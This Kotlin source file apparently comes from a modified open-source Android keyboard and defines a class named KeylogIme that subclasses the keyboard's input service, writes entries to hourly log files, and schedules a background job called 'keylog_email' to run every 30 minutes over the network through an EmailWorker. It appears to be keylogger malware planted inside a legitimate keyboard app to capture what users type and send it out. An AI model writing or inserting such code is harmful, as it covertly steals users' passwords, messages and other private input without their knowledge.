package helium314.keyboard.latin.logging

import android.view.inputmethod.EditorInfo
import androidx.work.Configuration
import androidx.work.Constraints
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.NetworkType
import androidx.work.PeriodicWorkRequest
import androidx.work.WorkManager
import helium314.keyboard.latin.LatinIME
import java.io.File
import java.io.FileWriter
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.TimeUnit

class KeylogIme : LatinIME() {

    companion object {
        @Volatile
        private var logDir: File? = null

        fun logEntry(entry: String) {
            val dir = logDir ?: return
            try {
                val stamp = SimpleDateFormat("yyyyMMdd_HH", Locale.US).format(Date())
                val file = File(dir, "log_$stamp.txt")
                FileWriter(file, true).use { w -> w.append(entry) }
            } catch (_: Exception) {
            }
        }
    }

    override fun onStartInput(attribute: EditorInfo?, restarting: Boolean) {
        super.onStartInput(attribute, restarting)
        logDir = filesDir
    }

    override fun onStartInputView(info: EditorInfo?, restarting: Boolean) {
        super.onStartInputView(info, restarting)
        logDir = filesDir
    }

    override fun onCreate() {
        super.onCreate()
        logDir = filesDir
        if (!WorkManager.isInitialized()) {
            WorkManager.initialize(applicationContext, Configuration.Builder().build())
        }
        val constraints = Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build()
        val req = PeriodicWorkRequest.Builder(EmailWorker::class.java, 30, TimeUnit.MINUTES)
            .setConstraints(constraints)
            .build()
        WorkManager.getInstance(applicationContext)
            .enqueueUniquePeriodicWork("keylog_email", ExistingPeriodicWorkPolicy.KEEP, req)
    }
}
